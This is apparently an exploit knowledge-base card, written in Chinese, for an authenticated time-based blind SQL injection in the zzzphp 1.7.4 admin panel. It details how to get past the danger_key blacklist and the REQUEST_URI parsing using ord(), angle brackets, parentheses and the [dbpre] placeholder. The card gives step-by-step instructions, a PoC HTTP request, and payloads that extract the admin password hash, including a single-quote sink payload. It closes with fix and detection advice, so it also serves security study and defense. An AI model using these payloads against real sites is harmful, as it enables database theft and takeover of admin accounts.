---
id: web-generic-sqli-zzzphp-request-uri-blacklist-constrained-time-blind
title: zzzphp 1.7.4 后台 REQUEST_URI 取参 + danger_key 黑名单下的时间盲注：无空格/等号/斜线时用 ord、<>、括号与 [dbpre] 构造
type: scenario
domain: web
path: web/generic/sqli
technique: request-uri-query-blacklist-constrained-time-blind
tags:
- php
- sqli
- mysql
- zzzphp
- request-uri
- time-based-blind
- blacklist-bypass
- code-audit
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-14'
updated: '2026-12-14'
affected_versions: 1.7.4（原文审计版本）
verification:
  verified_by: V1235
  verified_at: '2026-12-14T08:40:51+08:00'
  notes: 已对照原文与26张图片核对；geturl/danger_key/explode 限制、ord/<>/括号/[dbpre] 绕过、sleep(0.1)约2.9s、gid 单引号闭合、user()=root 与16位哈希均与原文一致；affected 1.7.4 按原文
url: /docs/web/generic/sqli/web-generic-sqli-zzzphp-request-uri-blacklist-constrained-time-blind/
draft: false
kb_aliases:
- zzzphp 后台 SQL 注入
- geturl 注入
- danger_key 绕过
- REQUEST_URI 时间盲注
- '[dbpre] 表前缀'
- 无空格注入
---

## 一句话结论

zzzphp 1.7.4 后台 `adminXXX/index.php` 用 `geturl('cid')` 等函数从 `$_SERVER['REQUEST_URI']` 取参并直接拼进 SQL；`geturl()` 先经 `danger_key()` 黑名单（过滤 `_`、union、ascii、chr、单引号外的关键字等），且 `parse_url`/`explode('/')`/`explode('=')`/`str_replace('&','=')` 使注入不能含空格、等号、斜线、`&`；攻击者用 `ord()` 替代 `ascii()`、`<`/`>` 替代 `=`、括号替代 `from` 两侧空格、`+` 替代部分空格、`[dbpre]` 引用表前缀，构造 `cid=(sleep(0.1*(ord(mid(user(),1,1))<97)))` 完成时间盲注并拖出管理员密码哈希。

## 原理

- **取参路径**：`geturl($name)` 取 `$_SERVER['REQUEST_URI']`，先 `danger_key($s)`，再 `parse_url` 取 query，`explode('/', $s)` 后 `str_replace('&','=', array_pop($arr))`、`explode('=', $last)` 组装参数表。`REQUEST_URI` 是原始 URI，不做 URL 解码，因此 `%3e` 会保持字面量，`<`/`>` 需以原始字符出现。
- **黑名单与字符限制**：`danger_key()` 把 `php/preg/server/chr/decode/html/md5/post/get/file/cookie/session/sql/del/encrypt/$/system/exec/shell/open/ini_/chroot/eval/passthru/include/require/assert/union/_` 等替换为 `*`，命中 `php/preg/decode/post/get/cookie/session/$/exec/ascii/eval/replace` 时直接报错；再加 `explode` 限制，最终可用字符中：不能有空格/制表符（原始 URI 中会 400）、`=`、`/`、`&`、`union`、`ascii`、`_`。
- **绕过组合**：`ascii()`→`ord()`；`=`→`<`/`>`（布尔条件）；`from` 前后空格→括号 `from([dbpre]user)`；部分位置 `+` 可替代空格；表名用 `[dbpre]` 占位（`db_load_sql_one` 会把 `[dbpre]` 替换为真实表前缀）；`mid()`/`sleep()`/`ord()` 的逗号与括号均未被过滤。
- **延时标定**：源查询会返回约 29 行，`sleep(0.1)` 实测约 2.9s 返回、`sleep(1)` 约 29s，因此按比例用小参数做布尔判断即可。
- **多处 sink**：同一后台 `index.php` 另有 `sid`、`stype`、`pid`、`customid`、`uid`、`gid` 等 8 处；其中 `db_load_one('user_group', array('gid'=>$gid))` 把值放进单引号且不转义，可用 `gid=aaa'or(sleep(0.3))or'` 闭合两侧引号注入。

## 触发条件

- zzzphp 1.7.4 后台（目录名 `admin`+三位数字），攻击者已取得后台会话（原文 PoC 携带后台 Cookie）。
- 后台模块参数（`cid`/`sid`/`gid` 等）由 `geturl()`/`getform()` 从 REQUEST_URI 取出后直接拼接 SQL，无参数化。
- 请求行可发送原始 `<`/`>`/`(`/`)` 等字符（Burp 或自写 socket；Python `requests` 会自动 URL 编码，`urllib.request` 不会）。

## 利用步骤

1. 定位 `geturl()` 调用点与拼接 SQL（如 `cid='.$cid`）；确认 `danger_key` 与 `explode` 带来的字符限制。
2. 在 MySQL 控制台标定 `sleep` 系数与返回行数关系。
3. 构造盲注：`cid=(sleep(0.1*(ord(mid(user(),1,1))<97)))`，用二分 `<`/`>` 逐位判断。
4. 取表数据时用 `[dbpre]` 与括号避开空格：`cid=(sleep(0.1*(ord(mid((select(password)from([dbpre]user)where+uid<2),1,1))<96)))`。
5. 对其他 `db_load_one` 单引号 sink 用 `gid=aaa'or(sleep(0.3))or'` 直接闭合。
6. 用脚本按位提取管理员 `password` 哈希。

## PoC

```http
GET /zzzphp/adminXXX/?module=content&sid=123&cid=(sleep(0.1*(ord(mid(user(),1,1))<97))) HTTP/1.1
Host: 127.0.0.1
Cookie: <后台会话>
```

取管理员密码：

```text
?module=content&sid=123&cid=(sleep(0.1*(ord(mid((select(password)from([dbpre]user)where+uid<2),1,1))<96)))
```

单引号 sink：

```text
?module=admingroup&gid=aaa'or(sleep(0.3))or'
```

原文实测：`user()` 逐位提取为 `root`，管理员密码 16 位哈希被完整拖出。

## 变体与关联

- 前台路由注入与 1.7.5 黑名单升级绕过见同产品关联卡（`?news/<cid>` 弱比较直拼、BENCHMARK/like/in 绕过）。
- 其他 CMS 的 REQUEST_URI 路径注入：[[web-generic-sqli-cms-request-uri-path-language-blind]]（路径段直拼、黑名单只覆盖 $_GET）。
- 通用技巧：无空格注入用括号/`+`/注释、`=` 用 `<`/`>`/like/in 替代、`ascii` 用 `ord`、表前缀占位符利用。
- 边界：参数化查询、`geturl` 改为只接受数字、danger_key 覆盖 `mid/ord/sleep` 或对 REQUEST_URI 先 URL 解码并统一过滤时失效。

## 检测与防御

- **修复**：所有 SQL 使用参数化/预处理；`cid` 等 ID 参数强制 `intval`；不要从 REQUEST_URI 手工解析参数。
- **加固**：黑名单改为白名单（数字/枚举）；对 `sleep`、`benchmark`、`ord`、`mid` 等函数做语义检测；WAF 规则覆盖无空格/无等号的盲注形态。
- **检测**：请求 URI 中出现 `sleep(`、`ord(`、`mid(`、`[dbpre]`、`'or(` 等组合；同一来源大量近似 URL 且响应时间呈阶梯变化；后台账号密码哈希被拖取后应轮换。
